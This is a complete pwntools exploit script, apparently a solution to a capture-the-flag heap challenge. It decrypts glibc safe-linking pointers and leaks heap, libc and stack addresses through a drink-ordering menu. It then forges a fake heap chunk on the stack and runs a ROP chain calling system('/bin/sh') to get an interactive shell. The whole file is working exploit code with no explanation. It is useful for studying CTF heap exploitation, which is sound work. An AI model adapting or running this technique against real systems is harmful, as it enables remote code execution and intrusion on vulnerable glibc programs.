#!/usr/bin/env python3

from pwn import *

context.clear(arch='amd64', os='linux')

BIN  = './chall'
LIBC = './libc.so.6'

POP3 = 0x000000000012602d # : pop rbx ; pop r14 ; pop rbp ; ret
RET  = 0x000000000002882f # : ret

def start():
  global io
  io = remote('localhost', 31337) if args.LOCAL else remote(sys.argv[1], int(sys.argv[2]))
  io.recvline()

def stop():
  global io
  io.close()

def rnd(N):
  return b''.join(random.choice(string.ascii_letters + string.digits).encode() for _ in range(N))

def decrypt_safelink(ptr):
  key   = 0
  plain = 0
  for i in range(1, 6):
    bits = 64-12*i
    if bits < 0:
      bits = 0
    plain = ((ptr ^ key) >> bits) << bits
    key   = plain >> 12
  return plain

def menu(choice):
  io.sendlineafter(b'> ', str(choice).encode())

def add(s):
  menu(1)
  io.sendlineafter(b'order? ', s)

def add_unique(s=b'XXXX'):
  key = rnd(8)
  add(key + s)
  return key

def delete(s):
  menu(2)
  io.sendlineafter(b'drink? ', s)

def xpl01t():

  start()

  libc = ELF(LIBC)

  biba = b'BIBA' + rnd(0x10) + b'XXXX'
  boba = b'BOBA' + rnd(0x10) + b'XXXXYYYY'
  junk = b'JUNK' + rnd(0x10) + b'ZZZZ'

  add(junk)
  add(biba)
  add(junk)
  add(boba)
  add(biba)
  add(biba)
  add(boba)
  add(biba)
  add(boba)

  delete(b'YYYY')
  delete(b'XXXX')
  delete(b'XXXX')

  io.recvline()
  io.recvuntil(b'You just drank ')
  leak = io.recvline()
  mangled_heap, tcache_key = u64(leak[0x00:0x08]), u64(leak[0x08:0x10])
  log.info(f'mangled heap @ {mangled_heap:#x}')
  log.info(f'tcache key   @ {tcache_key:#x}')
  heap  = decrypt_safelink(mangled_heap)
  heap &= ~0xFFF
  heap -= 0x14000
  log.info(f'heap         @ {heap:#x}')
  assert(heap & 0xFFF == 0x000)
  pause()  


  add(b'Z'*0x20 + (p64(heap+0x142f0+0x10) + p64(0x08) + p64(0x08) + p64(0x00)) * 0x40)
  for _ in range(0x20):
    add(b'ZZZZ')
  add(b'\x70' + b'X'*0x10)
  delete(b'\x70')

  io.recvline()
  io.recvuntil(b'You just drank ')
  leak = io.recvline()
  libc_leak = u64(leak[0x00:0x08])
  log.info(f'libc leak    @ {libc_leak:#x}')
  libc.address = libc_leak - 0x203b70
  log.info(f'libc         @ {libc.address:#x}')
  assert(libc.address & 0xFFF == 0x000)
  pause()

  add(b'Z'*0x20 \
    + (p64(libc.symbols['environ']) + p64(0x08) + p64(0x08) + p64(0x00)) * 0x70 \
    + (p64(heap + 0x153a0) + p64(0x10) + p64(0x10) + p64(0x00)) * 0x10)
  for _ in range(0x40):
    add(b'ZZZZ')
  add(b'\x7f' + b'X'*0x10)
  delete(b'\x7f')

  io.recvline()
  io.recvuntil(b'You just drank ')
  leak = io.recvline()
  stack_leak = u64(leak[0x00:0x08])
  if stack_leak >> 48 != 0:
    io.recvuntil(b'You just drank ')
    leak = io.recvline()
    stack_leak = u64(leak[0x00:0x08])
  log.info(f'stack leak   @ {stack_leak:#x}')
  rop_loc = stack_leak - 0x130
  log.info(f'ROP loc      @ {rop_loc:#x}')
  fake_chunk = stack_leak - 0x1b8 - 0x10
  log.info(f'fake chunk   @ {fake_chunk:#x}')
  fake_chunk_sz = 0x140
  pause()

  for _ in range(0x20):
    delete(b'ZZZZ')
  add(b'XXXXXXXX' + p64(fake_chunk_sz)\
    + b'XXXXXXXX' + p64(fake_chunk_sz)\
    + b'XXXXXXXX' + p64(fake_chunk_sz)\
    + rnd(0x1ac0-0x50) + p64(fake_chunk + 0x10) + p64(0xb1b4b0b4) + p32(0xb1b4b0b4))
  delete(b'XXXXXXXX' + p32(fake_chunk_sz) + b'\x00\x00')
  add(p64(0x00)+p64(0x130))

  p  = b''
  p += p64(heap + 0x145e0 + 0x10)
  p += p64(0x00)
  p += p64(0x120)
  p += p64(0x00)
  p += p64(0x1337deadbeef) * 0x03
  p += p64(libc.address + RET)
  p += p64(libc.address + RET)
  p += p64(libc.address + POP3)
  p += p64(heap + 0x16e40)
  p += p64(heap + 0x16e40)
  p += p64(heap + 0x17e40)

  rop = ROP(libc)
  rop.raw(rop.ret.address)
  rop.call(libc.symbols['system'], (next(libc.search(b'/bin/sh\x00')),))

  p += rop.chain()
  p  = p.ljust(0x130, b'X')

  add(p)

  io.sendline(b'echo s41nt0l3xus')
  io.recvuntil(b's41nt0l3xus\n')
  io.interactive()

if __name__ == '__main__':
  xpl01t()
